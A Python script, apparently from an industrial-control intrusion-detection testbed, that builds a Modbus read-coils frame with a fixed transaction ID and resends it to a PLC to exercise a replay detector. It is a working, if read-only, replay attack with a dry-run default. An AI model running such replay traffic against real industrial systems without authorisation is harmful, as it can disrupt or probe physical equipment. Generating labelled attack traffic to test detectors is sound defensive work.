"""Replay attack -- capture a legitimate Modbus request and resend the exact
same bytes (same MBAP transaction ID, same payload) later. Exercises Stage 5
(sequence_replay): a real client's transaction ID increments every call, so
an exact repeat is a strong, near-unforgeable replay signature -- see
collectors/sniffer.py's `_is_replay()`.

Read-only by construction here (crafts a read-coils request) -- safe, never
touches the SSR/motor. A write replay would physically actuate the SSR and
isn't what this script does.

    python attack/replay.py --yes
"""
from __future__ import annotations

import argparse
import socket
import struct
import sys
import time

from lib import labelled_run, load_config, target


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--repeats", type=int, default=5, help="how many times to resend the captured request")
    p.add_argument("--interval", type=float, default=1.0, help="seconds between resends")
    p.add_argument("--yes", action="store_true",
                    help="actually run against the real PLC -- without this, dry-run only")
    return p.parse_args()


def replay(cfg: dict, repeats: int, interval: float) -> None:
    plc = cfg["plc"]
    # Hand-craft one legitimate-looking read-coils request with a FIXED
    # transaction ID, then send the IDENTICAL bytes multiple times over
    # fresh connections -- a real replay: the attacker doesn't need to know
    # anything about the protocol beyond "resend what I captured."
    txn = 0xBEEF
    pdu = struct.pack(">BHH", 1, plc["coil_ssr"], 1)  # FC1, read 1 coil at coil_ssr
    mbap = struct.pack(">HHHB", txn, 0, len(pdu) + 1, plc["unit_id"])
    frame = mbap + pdu

    ip, port = target(cfg)
    for i in range(repeats):
        s = socket.create_connection((ip, port), timeout=3)
        s.sendall(frame)
        s.recv(256)
        s.close()
        print(f"replay: sent captured request {i + 1}/{repeats} (txn={txn:#06x})")
        if i < repeats - 1:
            time.sleep(interval)


def main() -> int:
    args = parse_args()
    cfg = load_config()
    plc = cfg["plc"]

    if not args.yes:
        print(f"DRY RUN -- would replay one captured read-coils request {args.repeats} times against "
              f"{plc['ip']}:{plc['port']}, {args.interval}s apart")
        print("Pass --yes to actually run this against the hardware. Read-only, never touches the SSR/motor.")
        return 0

    with labelled_run("replay", params=vars(args)):
        replay(cfg, args.repeats, args.interval)
    return 0


if __name__ == "__main__":
    sys.exit(main())
